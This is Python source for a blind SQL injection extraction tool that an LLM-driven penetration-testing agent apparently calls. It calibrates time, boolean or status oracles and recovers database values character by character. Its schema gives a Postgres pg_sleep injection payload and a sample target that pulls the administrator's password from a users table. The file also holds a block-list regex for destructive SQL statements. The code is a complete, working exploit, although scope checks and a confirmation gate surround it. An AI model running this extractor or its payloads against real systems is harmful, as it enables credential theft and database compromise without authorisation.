"""盲注数据提取适配器（time/boolean oracle 逐字符二分，利用级门控）。

第十轮实验（scripts/pe2_buglog.md）的教训武器化：time-blind SQLi 已验证
（F-001）却无提取武器——sqli-exploit 只支持 UNION/error 通道与三个硬编码
目标，参数化查询堵死 UNION/error 后，引擎被迫用浏览器手工搭建提取循环
（T19→T20→T21→T22），大半窗口耗在"发明测量通道"上。本适配器把 150+ 次
LLM 步坍缩成一次工具调用：内部完成 oracle 校准、LENGTH 测长、逐字符
ASCII 二分；时延噪声鲁棒（confirm_rounds 多数表决 + 歧义带补测）；
fail-closed（校准不过/连续请求异常/判定无共识即报错，不产 finding、
不瞎猜，部分结果放 data.partial 供调试）。

请求实现：裸 urllib.request（与 http_fp 的 urllib 回退同代理语义——
Windows 吃注册表系统代理；不走 curl_cffi 指纹层，要的是精确计时与控制），
time.monotonic() 计时，per-request timeout = delay*3 + baseline*2，
每请求先过 ctx.scope.require（scope 校验 + min_interval 节流）。
只读提取：payload_template/target_expr 含破坏性语句直接拒绝（对齐
sqli-exploit 的"只做提取，不写不删"边界）。
"""

from __future__ import annotations

import re
import time
import urllib.error
import urllib.parse
import urllib.request

from camty.adapters.base import RunContext, ToolAdapter, ToolResult

DEFAULT_CHARSET = "".join(chr(code) for code in range(32, 127))  # 可打印 ASCII

MAX_CONSECUTIVE_FAILURES = 5   # 连续请求异常 → fail-closed
_CONSENSUS_ROUNDS = 3          # 判定无共识时整轮重试上限
DESTRUCTIVE_SQL_RE = re.compile(
    r"\b(drop\s+(table|database|schema)|truncate\s+table|delete\s+from"
    r"|insert\s+into|update\s+\w+\s+set|alter\s+table)\b",
    re.I,
)


class _OracleFailure(RuntimeError):
    """提取失败（校准不过 / 连续请求异常 / 判定无共识）。fail-closed，不产 finding。"""


class _BlindExtractor:
    """单次提取会话：校准 → LENGTH 二分测长 → 逐字符 ASCII 二分。

    time oracle 计时语义：EXPR 为假响应快（baseline 附近）、为真响应慢
    delay 秒；单次测量落在歧义带（baseline+0.3*delay ~ baseline+0.7*delay）
    不投票，重复测量取多数（confirm_rounds，噪单次不致错判）。
    """

    def __init__(self, *, scope, url, method, body_template, headers,
                 payload_template, oracle, true_marker, false_marker,
                 target_expr, max_len, charset, delay, confirm_rounds, substr_fn):
        self.scope = scope
        self.url = url
        self.method = method
        self.body_template = body_template
        self.headers = dict(headers)
        self.payload_template = payload_template
        self.oracle = oracle
        self.true_marker = true_marker
        self.false_marker = false_marker
        self.target_expr = target_expr
        self.max_len = max_len
        self.codes = sorted({ord(ch) for ch in charset})
        self.delay = delay
        self.confirm_rounds = max(1, confirm_rounds)
        self.substr_fn = substr_fn or "SUBSTRING"
        # 会话状态（适配器单例共享，逐请求状态全在这里，不落 self）
        self.requests_sent = 0
        self.consecutive_failures = 0
        self.baseline = 0.0
        self.timeout = delay * 3 + 10.0      # 校准前先给宽超时，校准后收紧
        self.log: list[str] = []
        self.warnings: list[str] = []
        self.partial = ""
        self._started = time.monotonic()

    # ---------- 请求层 ----------

    def _render_payload(self, expr: str) -> str:
        delay_token = str(self.delay) if self.oracle == "time" else "0"
        return self.payload_template.replace("{EXPR}", expr).replace("{DELAY}", delay_token)

    def _request(self, expr: str) -> tuple[float | None, str, int]:
        """发一次 oracle 请求，返回 (耗时, 响应体, HTTP 状态)；网络异常返回 (None, "", 0)。

        每请求先过 scope（校验 + min_interval 节流）；异常计连续失败，
        连续 MAX_CONSECUTIVE_FAILURES 次 → fail-closed。
        """
        self.scope.require(self.url)
        payload = self._render_payload(expr)
        headers = {k: (v.replace("{PAYLOAD}", payload) if isinstance(v, str) else v)
                   for k, v in self.headers.items()}
        if self.method == "POST":
            headers.setdefault("Content-Type", "application/x-www-form-urlencoded")
            data = self.body_template.replace("{PAYLOAD}", payload).encode("utf-8")
            target = self.url
        else:
            data = None
            target = self.url.replace("{PAYLOAD}", urllib.parse.quote(payload))
        req = urllib.request.Request(target, data=data, headers=headers, method=self.method)
        start = time.monotonic()
        try:
            with urllib.request.urlopen(req, timeout=self.timeout) as resp:
                body = resp.read().decode("utf-8", "replace")
                status = resp.status
        except urllib.error.HTTPError as exc:
            # 4xx/5xx 也携带 oracle 答案（延时已发生/页面已渲染），按正常测量处理
            try:
                body = exc.read().decode("utf-8", "replace")
            except (OSError, ValueError):
                body = ""
            status = exc.code
        except (urllib.error.URLError, TimeoutError, OSError) as exc:
            self.requests_sent += 1
            self.consecutive_failures += 1
            self.log.append(
                f"#{self.requests_sent} 异常({self.consecutive_failures}/"
                f"{MAX_CONSECUTIVE_FAILURES}): {exc!r} EXPR={expr!r}")
            if self.consecutive_failures >= MAX_CONSECUTIVE_FAILURES:
                raise _OracleFailure(
                    f"连续 {MAX_CONSECUTIVE_FAILURES} 次请求异常（{exc!r}），fail-closed") from exc
            return None, "", 0
        elapsed = time.monotonic() - start
        self.requests_sent += 1
        self.consecutive_failures = 0
        self.log.append(f"#{self.requests_sent} [{elapsed:.3f}s HTTP {status}] {expr!r}")
        return elapsed, body, status

    # ---------- 测量层 ----------

    def _single(self, expr: str) -> bool | None:
        """单次测量：True/False/None（None = 时延落歧义带或 marker 不明确）。"""
        elapsed, body, status = self._request(expr)
        if elapsed is None:
            return None
        if self.oracle == "time":
            if elapsed >= self.baseline + self.delay * 0.7:
                return True
            if elapsed <= self.baseline + self.delay * 0.3:
                return False
            return None
        if self.oracle == "status":
            return status >= 500
        has_true = self.true_marker in body
        if not self.false_marker:
            # 缺失型 marker：真值响应含 true_marker，假值响应不含（如 500 错误页 / Welcome back）
            return has_true
        has_false = self.false_marker in body
        if has_true and not has_false:
            return True
        if has_false and not has_true:
            return False
        return None

    def _vote(self, expr: str) -> bool | None:
        """confirm_rounds 次测量多数表决；歧义不占票、补测（上限 rounds+4）。"""
        majority = self.confirm_rounds // 2 + 1
        cap = self.confirm_rounds + 4
        votes_true = votes_false = attempts = 0
        while attempts < cap and votes_true < majority and votes_false < majority:
            vote = self._single(expr)
            attempts += 1
            if vote is True:
                votes_true += 1
            elif vote is False:
                votes_false += 1
        if votes_true >= majority:
            return True
        if votes_false >= majority:
            return False
        return None

    def _decide(self, expr: str) -> bool:
        """二分判定入口：无共识整轮重试（上限 _CONSENSUS_ROUNDS），仍无共识 → fail-closed。"""
        for _ in range(_CONSENSUS_ROUNDS):
            vote = self._vote(expr)
            if vote is not None:
                return vote
        raise _OracleFailure(f"判定无共识（测量持续歧义）: {expr!r}")

    # ---------- 校准 ----------

    def calibrate(self) -> None:
        """oracle 校准：纯真/纯假各测；时延/marker 达不到预期 → fail-closed（不瞎猜）。"""
        if self.oracle == "status":
            if self._decide("1=1") is not True:
                raise _OracleFailure(
                    "status oracle 校准失败：1=1 响应状态未达 5xx（oracle 不生效，不瞎猜）")
            if self._decide("1=2") is not False:
                raise _OracleFailure(
                    "status oracle 校准失败：1=2 响应状态为 5xx（oracle 不生效，不瞎猜）")
            self.baseline = 0.0
            self.timeout = 30.0
            return
        if self.oracle == "boolean":
            if self._decide("1=1") is not True:
                raise _OracleFailure(
                    "boolean oracle 校准失败：1=1 响应不含 true_marker（marker 不生效，不瞎猜）")
            if self._decide("1=2") is not False:
                raise _OracleFailure(
                    "boolean oracle 校准失败：1=2 响应命中 true_marker（marker 不生效，不瞎猜）")
            elapsed, _, _ = self._request("1=2")   # 假基线仅供超时计算
            self.baseline = elapsed if elapsed is not None else 1.0
            self.timeout = max(self.delay * 3 + self.baseline * 2, 5.0 + self.delay * 2)
            return
        # time oracle：min 统计抗噪声——时延抖动只会让测量变慢，min 逼近真值；
        # 若连最快的真值测量都达不到 60% 期望时延，oracle 就是没有生效。
        attempts = max(2, self.confirm_rounds)
        falses: list[float] = []
        trues: list[float] = []
        for _ in range(attempts):
            elapsed, _, _ = self._request("1=2")
            if elapsed is not None:
                falses.append(elapsed)
        for _ in range(attempts):
            elapsed, _, _ = self._request("1=1")
            if elapsed is not None:
                trues.append(elapsed)
        if not falses or not trues:
            raise _OracleFailure("校准请求全部异常（oracle 不可达），fail-closed")
        self.baseline = min(falses)
        true_elapsed = min(trues)
        latency = true_elapsed - self.baseline
        self.timeout = max(self.delay * 3 + self.baseline * 2, 5.0 + self.delay * 2)
        self.log.append(
            f"校准: 假基线={self.baseline:.3f}s 真值最快={true_elapsed:.3f}s "
            f"时延={latency:.3f}s（期望 {self.delay:g}s）")
        if latency < self.delay * 0.6:
            raise _OracleFailure(
                f"time oracle 校准失败：真值时延 {latency:.2f}s < 期望 {self.delay:g}s 的 60%"
                "（1=1 未触发预期延时：payload 语法不符/延时函数不可用/时延被吞——fail-closed 不瞎猜）")

    # ---------- 测长 ----------

    def measure_length(self) -> int:
        """LENGTH 二分：找最小 n∈[0, max_len] 使 LENGTH((expr)) <= n 为真。

        上界判定也为假（长度超 max_len）→ 按 max_len 截断提取并给 warning。
        """
        if not self._decide(f"LENGTH(({self.target_expr})) <= {self.max_len}"):
            self.warnings.append(
                f"LENGTH 超过 max_len={self.max_len}（上界判定为假），按 max_len 截断提取")
            return self.max_len
        lo, hi = 0, self.max_len
        while lo < hi:
            mid = (lo + hi) // 2
            if self._decide(f"LENGTH(({self.target_expr})) <= {mid}"):
                hi = mid
            else:
                lo = mid + 1
        self.log.append(f"测长: {lo}")
        return lo

    # ---------- 逐字符 ----------

    def extract_chars(self, length: int) -> str:
        """位置 1..length 逐字符 ASCII 二分（charset 范围）。

        先验上界（超 charset 上界 → warning 占位）；二分区间从下界-1 起，
        收敛到下界-1 说明字符低于 charset 下界 → warning 占位——两向都有
        诚实边界，不静默给错字符。partial 随时更新（中断时调试可见）。
        """
        low_bound = self.codes[0] - 1
        high = self.codes[-1]
        chars: list[str] = []
        for pos in range(1, length + 1):
            probe = f"ASCII({self.substr_fn}(({self.target_expr}),{pos},1))"
            if not self._decide(f"{probe} <= {high}"):
                chars.append("?")
                self.warnings.append(f"位置 {pos} 字符 ASCII > {high}（超出 charset 上界），以 ? 占位")
            else:
                lo, hi = low_bound, high
                while lo < hi:
                    mid = (lo + hi) // 2
                    if self._decide(f"{probe} <= {mid}"):
                        hi = mid
                    else:
                        lo = mid + 1
                if lo == low_bound:
                    chars.append("?")
                    self.warnings.append(
                        f"位置 {pos} 字符 ASCII < {self.codes[0]}（低于 charset 下界），以 ? 占位")
                elif lo not in self.codes:
                    chars.append("?")
                    self.warnings.append(f"位置 {pos} ASCII={lo} 不在 charset 集合内，以 ? 占位")
                else:
                    chars.append(chr(lo))
            self.partial = "".join(chars)
        return self.partial

    # ---------- 报告 ----------

    def report(self, value: str, length: int | None) -> str:
        lines = [
            "[sqli-blind-extract] 盲注提取报告",
            f"目标: {self.method} {self.url}",
            f"oracle: {self.oracle} | target_expr: {self.target_expr!r}",
            f"参数: max_len={self.max_len} delay={self.delay} "
            f"confirm_rounds={self.confirm_rounds}",
            f"校准: 假基线={self.baseline:.3f}s per-request 超时={self.timeout:.1f}s",
            f"长度: {length if length is not None else '未知'}",
            f"请求统计: 共 {self.requests_sent} 次 / 总耗时 "
            f"{time.monotonic() - self._started:.1f}s",
            f"警告: {self.warnings if self.warnings else '无'}",
            f"提取结果: {value!r}",
            "逐请求日志:",
            *self.log,
        ]
        return "\n".join(lines)


class SqliBlindExtractAdapter(ToolAdapter):
    name = "sqli-blind-extract"
    description = (
        "盲注数据提取（time/boolean/status oracle）：给定注入请求模板与目标 SQL 表达式，"
        "内部跑逐字符二分提取循环——一次调用完成整段数据提取（替代上百次手工计时请求）。"
        "oracle 支持 time（延时）、boolean（响应体 marker，false_marker 可留空做缺失判定）、"
        "status（真值返回 5xx 错误页）；Oracle 数据库把 substr_fn 设为 SUBSTR。"
        "自带 1=1/1=2 校准，校准不过 fail-closed。"
    )
    requires_confirm = True
    requires_finding = False  # 自验证：先做 1=1/1=2 oracle 校准，校准不过 fail-closed

    def available(self) -> bool:
        return True  # 自研纯 Python，无外部二进制依赖

    def tool_schema(self) -> dict:
        return {
            "type": "object",
            "properties": {
                "finding_id": {
                    "type": "string",
                    "description": "可选：台账 finding ID（本工具自带 oracle 校准，不强制）",
                },
                "request": {
                    "type": "object",
                    "description": "注入请求模板：目标 URL 与载体（POST 表单为主）",
                    "properties": {
                        "url": {
                            "type": "string",
                            "description": "目标 URL（scope 校验；GET 时 URL 内用 {PAYLOAD} 占位）",
                        },
                        "method": {
                            "type": "string",
                            "enum": ["GET", "POST"],
                            "description": "默认 POST",
                        },
                        "body_template": {
                            "type": "string",
                            "description": "POST 请求体模板，必须含 {PAYLOAD} 占位"
                                          "（csrf 等其余字段按词面填好）",
                        },
                        "headers": {
                            "type": "object",
                            "description": "额外请求头（Content-Type 默认 "
                                          "application/x-www-form-urlencoded）",
                        },
                    },
                    "required": ["url"],
                },
                "payload_template": {
                    "type": "string",
                    "description": "注入载荷模板，含 {EXPR}（布尔表达式占位）；time oracle "
                    "另含 {DELAY}（真值时延秒）。示例（Postgres）："
                    "x'|| (SELECT CASE WHEN ({EXPR}) THEN pg_sleep({DELAY}) ELSE pg_sleep(0) END)-- ",
                },
                "oracle": {
                    "type": "string",
                    "enum": ["time", "boolean", "status"],
                    "description": "默认 time：EXPR 为假响应快、为真响应慢 delay 秒；"
                    "boolean：响应体 marker 判真假（给 true_marker；false_marker 可留空表示"
                    "假值响应不含 true_marker）；status：真值响应 HTTP 5xx、假值非 5xx",
                },
                "true_marker": {
                    "type": "string",
                    "description": "boolean oracle 必填：响应体含此串判真",
                },
                "false_marker": {
                    "type": "string",
                    "description": "boolean oracle 可选：响应体含此串判假；留空表示"
                    "真值响应含 true_marker、假值响应不含（缺失型判定）",
                },
                "substr_fn": {
                    "type": "string",
                    "description": "数据库截取函数名，默认 SUBSTRING；Oracle 传 SUBSTR",
                    "default": "SUBSTRING",
                },
                "target_expr": {
                    "type": "string",
                    "description": "要提取的 SQL 表达式，如 "
                    "(SELECT password FROM users WHERE username='administrator')",
                },
                "max_len": {
                    "type": "integer",
                    "description": "长度上限（先测 LENGTH 再逐字符），默认 32",
                },
                "charset": {
                    "type": "string",
                    "description": "候选字符集（逐字符二分范围），默认可打印 ASCII 32..126；"
                    "提取 hash 之类可传 0123456789abcdef",
                },
                "delay": {
                    "type": "number",
                    "description": "time oracle 真值时延秒数，默认 3.0",
                },
                "confirm_rounds": {
                    "type": "integer",
                    "description": "每个二分判定的重复测量次数（多数表决抗时延噪声），默认 2",
                },
            },
            "required": ["request", "payload_template", "target_expr"],
        }

    def _reject(self, ctx: RunContext, args: dict, reason: str) -> ToolResult:
        ctx.audit.record(
            self.name, {"finding_id": args.get("finding_id")},
            ok=False, note=f"参数拒绝: {reason}")
        return ToolResult(
            summary=f"盲注提取失败: {reason}",
            data={"error": reason, "requests_sent": 0},
        )

    def run(self, args: dict, ctx: RunContext) -> ToolResult:
        req = args.get("request") if isinstance(args.get("request"), dict) else {}
        url = str(req.get("url", "")).strip()
        method = str(req.get("method", "POST")).strip().upper()
        body_template = str(req.get("body_template", ""))
        headers = {str(k): str(v) for k, v in (req.get("headers") or {}).items()}
        payload_template = str(args.get("payload_template", ""))
        oracle = str(args.get("oracle", "time")).strip().lower()
        true_marker = str(args.get("true_marker", ""))
        false_marker = str(args.get("false_marker", ""))
        substr_fn = str(args.get("substr_fn", "SUBSTRING")).strip() or "SUBSTRING"
        target_expr = str(args.get("target_expr", "")).strip()
        raw_charset = args.get("charset") or DEFAULT_CHARSET
        if isinstance(raw_charset, (list, tuple, set)):
            charset = "".join(str(ch) for ch in raw_charset)
        else:
            charset = str(raw_charset)
        try:
            max_len = int(args.get("max_len", 32))
            delay = float(args.get("delay", 3.0))
            confirm_rounds = int(args.get("confirm_rounds", 2))
        except (TypeError, ValueError):
            return self._reject(ctx, args, "max_len/delay/confirm_rounds 必须是数字")

        # ---- 参数校验（fail-closed：不瞎发请求）----
        if not url or not target_expr:
            return self._reject(ctx, args, "缺少 request.url 或 target_expr")
        if method not in ("GET", "POST"):
            return self._reject(ctx, args, f"method 仅支持 GET/POST（收到 {method!r}）")
        if "{EXPR}" not in payload_template:
            return self._reject(ctx, args, "payload_template 必须含 {EXPR} 布尔表达式占位")
        if method == "POST" and "{PAYLOAD}" not in body_template:
            return self._reject(ctx, args, "POST 的 body_template 必须含 {PAYLOAD} 占位（其余字段如 csrf 按词面填好）")
        header_has_placeholder = any(
            "{PAYLOAD}" in str(v) for v in headers.values())
        if method == "GET" and "{PAYLOAD}" not in url and not header_has_placeholder:
            return self._reject(
                ctx, args,
                "GET 的 url 或 headers 值必须含 {PAYLOAD} 占位（如 Cookie: TrackingId={PAYLOAD}）")
        if oracle not in ("time", "boolean", "status"):
            return self._reject(ctx, args, "oracle 仅支持 time/boolean/status")
        if oracle == "boolean" and not true_marker:
            return self._reject(ctx, args, "boolean oracle 必须给 true_marker（false_marker 可留空）")
        if oracle == "time" and delay <= 0:
            return self._reject(ctx, args, "time oracle 的 delay 必须为正秒数")
        if not 1 <= max_len <= 1024:
            return self._reject(ctx, args, "max_len 越界（1..1024）")
        if not charset:
            return self._reject(ctx, args, "charset 不能为空")
        if not 1 <= confirm_rounds <= 10:
            return self._reject(ctx, args, "confirm_rounds 越界（1..10）")
        if DESTRUCTIVE_SQL_RE.search(payload_template + " " + target_expr):
            return self._reject(
                ctx, args, "payload_template/target_expr 含破坏性 SQL 语句（本工具只做只读提取）")

        # ---- scope 先过（范围外直接拒绝，一个请求都不发）----
        ctx.scope.require(url)

        extractor = _BlindExtractor(
            scope=ctx.scope, url=url, method=method, body_template=body_template,
            headers=headers, payload_template=payload_template, oracle=oracle,
            true_marker=true_marker, false_marker=false_marker,
            target_expr=target_expr, max_len=max_len, charset=charset,
            delay=delay, confirm_rounds=confirm_rounds, substr_fn=substr_fn,
        )
        try:
            extractor.calibrate()
            length = extractor.measure_length()
            value = extractor.extract_chars(length)
        except _OracleFailure as exc:
            evidence = ctx.save_evidence(self.name, extractor.report(extractor.partial, None))
            ctx.audit.record(
                self.name,
                {"url": url, "finding_id": args.get("finding_id"), "oracle": oracle},
                ok=False, note=str(exc),
            )
            return ToolResult(
                summary=f"盲注提取失败: {exc}",
                data={
                    "error": str(exc),
                    "partial": extractor.partial,   # 中途提取出的部分结果（调试可见，不算成功）
                    "oracle": oracle,
                    "requests_sent": extractor.requests_sent,
                },
                evidence=evidence,
            )

        # 提取本身即验证：数据真实来自 oracle 回答
        finding = {
            "template": "sqli/blind-extraction",
            "severity": "critical",
            "url": url,
            "detail": f"{target_expr}={value}",
            "verified": True,
        }
        evidence = ctx.save_evidence(self.name, extractor.report(value, length))
        ctx.audit.record(
            self.name,
            {"url": url, "finding_id": args.get("finding_id"), "oracle": oracle,
             "target_expr": target_expr},
            ok=True,
            note=f"提取成功 长度 {length} / {extractor.requests_sent} 请求",
        )
        short = target_expr if len(target_expr) <= 48 else target_expr[:45] + "..."
        return ToolResult(
            summary=f"盲注提取成功: {short}={value!r}（长度 {length}）",
            data={
                "findings": [finding],
                "extracted": value,
                "length": length,
                "oracle": oracle,
                "requests_sent": extractor.requests_sent,
                "warnings": extractor.warnings,
            },
            evidence=evidence,
        )
